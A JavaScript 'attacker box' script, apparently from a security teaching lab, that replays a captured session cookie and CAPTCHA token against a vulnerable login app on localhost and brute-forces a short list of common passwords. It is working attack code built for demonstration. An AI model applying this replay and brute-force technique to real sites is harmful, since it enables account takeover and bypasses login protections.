let storedSession = null;
let storedCaptcha = null;
let attackLog = [];

function logAttack(message, type = 'info') {
  const timestamp = new Date().toLocaleTimeString();
  attackLog.push({ timestamp, message, type });
  updateAttackLog();
}

function updateAttackLog() {
  const logDiv = document.getElementById('attackLog');
  if (attackLog.length === 0) {
    logDiv.innerHTML = '<div class="info">No attacks logged yet.</div>';
    return;
  }
  
  logDiv.innerHTML = attackLog.map(log => `
    <div class="log-entry">
      <span class="timestamp">[${log.timestamp}]</span>
      <span class="${log.type}">${log.message}</span>
    </div>
  `).reverse().join('');
}

function storeSession() {
  const sessionCookie = document.getElementById('sessionCookie').value.trim();
  const captchaToken = document.getElementById('captchaToken').value.trim();
  const resultDiv = document.getElementById('storeResult');
  
  if (!sessionCookie || !captchaToken) {
    resultDiv.style.display = 'block';
    resultDiv.innerHTML = '<span class="error"> Please provide both session cookie and CAPTCHA token</span>';
    return;
  }
  
  storedSession = sessionCookie;
  storedCaptcha = captchaToken;
  
  resultDiv.style.display = 'block';
  resultDiv.innerHTML = `
    <span class="success">Session data stored successfully!</span><br>
    <span class="info">Session: <code>${sessionCookie.substring(0, 20)}...</code></span><br>
    <span class="info">CAPTCHA: <code>${captchaToken}</code></span><br>
    <br>
    <span class="success">Ready to launch replay attacks!</span>
  `;
  
  logAttack('Session and CAPTCHA captured successfully', 'success');
  logAttack(`CAPTCHA Token: ${captchaToken}`, 'info');
}

async function launchAttack() {
  const resultDiv = document.getElementById('attackResult');
  const username = document.getElementById('username').value;
  const password = document.getElementById('password').value;
  
  if (!storedSession || !storedCaptcha) {
    resultDiv.innerHTML = '<span class="error">Please store session data first (Step 1)</span>';
    return;
  }
  
  resultDiv.innerHTML = '<span class="info">⏳ Launching attack...</span>';
  logAttack(`Attempting login: ${username}`, 'info');
  
  try {
    const response = await fetch('http://localhost:3000/login', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'Cookie': `connect.sid=${storedSession}`
      },
      body: `username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&captcha=${encodeURIComponent(storedCaptcha)}`,
      credentials: 'include'
    });
    
    const text = await response.text();
    
    // Check if login was successful
    if (text.includes('Welcome') || text.includes('success')) {
      resultDiv.innerHTML = `
        <span class="success">ATTACK SUCCESSFUL!</span><br><br>
        <span class="success">Login bypassed using replayed CAPTCHA token</span><br>
        <span class="info">Username: <code>${username}</code></span><br>
        <span class="info">Password: <code>${password}</code></span><br>
        <span class="info">CAPTCHA: <code>${storedCaptcha}</code> (reused)</span><br>
        <br>
        <span class="error">This demonstrates the vulnerability: The same CAPTCHA was used multiple times!</span>
      `;
      logAttack(`SUCCESSFUL LOGIN: ${username}`, 'success');
    } else if (text.includes('Invalid Credentials') || text.includes('Login failed')) {
      resultDiv.innerHTML = `
        <span class="error">Invalid credentials, but CAPTCHA was accepted!</span><br><br>
        <span class="info">This proves the CAPTCHA token is reusable.</span><br>
        <span class="info">The CAPTCHA validation passed, only password was wrong.</span><br>
        <br>
        <span class="success">Try different passwords to continue the attack.</span>
      `;
      logAttack(`Wrong password for ${username}, but CAPTCHA accepted`, 'error');
    } else if (text.includes('Invalid CAPTCHA')) {
      resultDiv.innerHTML = `
        <span class="error">CAPTCHA validation failed</span><br><br>
        <span class="error">The stored CAPTCHA may be incorrect or expired.</span><br>
        <span class="info">Go back to the vulnerable app, get a new CAPTCHA, and update Step 1.</span>
      `;
      logAttack('CAPTCHA rejected', 'error');
    } else {
      resultDiv.innerHTML = `
        <span class="info">Response received:</span><br>
        <pre style="max-height: 200px; overflow: auto; background: rgba(0,0,0,0.3); padding: 10px; border-radius: 4px; margin-top: 10px;">${text.substring(0, 500)}</pre>
      `;
      logAttack('Response received from target', 'info');
    }
  } catch (error) {
    resultDiv.innerHTML = `
      <span class="error">Network Error: ${error.message}</span><br><br>
      <span class="info">Make sure the vulnerable app is running on http://localhost:3000</span><br>
      <span class="info">Check CORS settings and network connectivity.</span>
    `;
    logAttack(`Network error: ${error.message}`, 'error');
  }
}

async function bruteForce() {
  const resultDiv = document.getElementById('attackResult');
  const username = document.getElementById('username').value;
  
  if (!storedSession || !storedCaptcha) {
    resultDiv.innerHTML = '<span class="error">Please store session data first (Step 1)</span>';
    return;
  }
  
  const passwords = ['admin123', 'password', 'password123', '12345678', 'qwerty', 'letmein'];
  
  resultDiv.innerHTML = `
    <span class="info">Launching brute-force attack...</span><br>
    <span class="info">Trying ${passwords.length} common passwords with the SAME CAPTCHA token</span><br>
    <span class="success">This would be impossible with a properly implemented CAPTCHA!</span>
  `;
  
  logAttack(`Starting brute-force attack on ${username}`, 'info');
  
  let attempts = 0;
  for (const pwd of passwords) {
    attempts++;
    await new Promise(resolve => setTimeout(resolve, 500)); // Delay for visibility
    
    try {
      const response = await fetch('http://localhost:3000/login', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/x-www-form-urlencoded',
          'Cookie': `connect.sid=${storedSession}`
        },
        body: `username=${encodeURIComponent(username)}&password=${encodeURIComponent(pwd)}&captcha=${encodeURIComponent(storedCaptcha)}`,
        credentials: 'include'
      });
      
      const text = await response.text();
      
      logAttack(`Attempt ${attempts}/${passwords.length}: ${pwd}`, 'info');
      
      if (text.includes('Welcome') || text.includes('success')) {
        resultDiv.innerHTML = `
          <span class="success">BRUTE-FORCE SUCCESS!</span><br><br>
          <span class="success">Password cracked: <code>${pwd}</code></span><br>
          <span class="info">Username: <code>${username}</code></span><br>
          <span class="info">Attempts: <code>${attempts}/${passwords.length}</code></span><br>
          <span class="info">CAPTCHA: <code>${storedCaptcha}</code> (reused ${attempts} times!)</span><br>
          <br>
          <span class="error">The same CAPTCHA token was accepted ${attempts} times!</span><br>
          <span class="error">This completely defeats the purpose of CAPTCHA protection.</span>
        `;
        logAttack(`CRACKED! Password found: ${pwd}`, 'success');
        return;
      }
    } catch (error) {
      logAttack(`Error on attempt ${attempts}: ${error.message}`, 'error');
    }
  }
  
  resultDiv.innerHTML += `
    <br><br>
    <span class="info">Brute-force completed: ${attempts} attempts made</span><br>
    <span class="info">All attempts used the SAME CAPTCHA token successfully</span><br>
    <span class="error">None of the common passwords matched, but the attack was still possible!</span>
  `;
  logAttack(`Brute-force completed: ${attempts} attempts`, 'info');
}

// Initialize
document.addEventListener('DOMContentLoaded', () => {
  logAttack('Attacker box initialized', 'success');
  logAttack('Ready to capture and replay CAPTCHA tokens', 'info');
});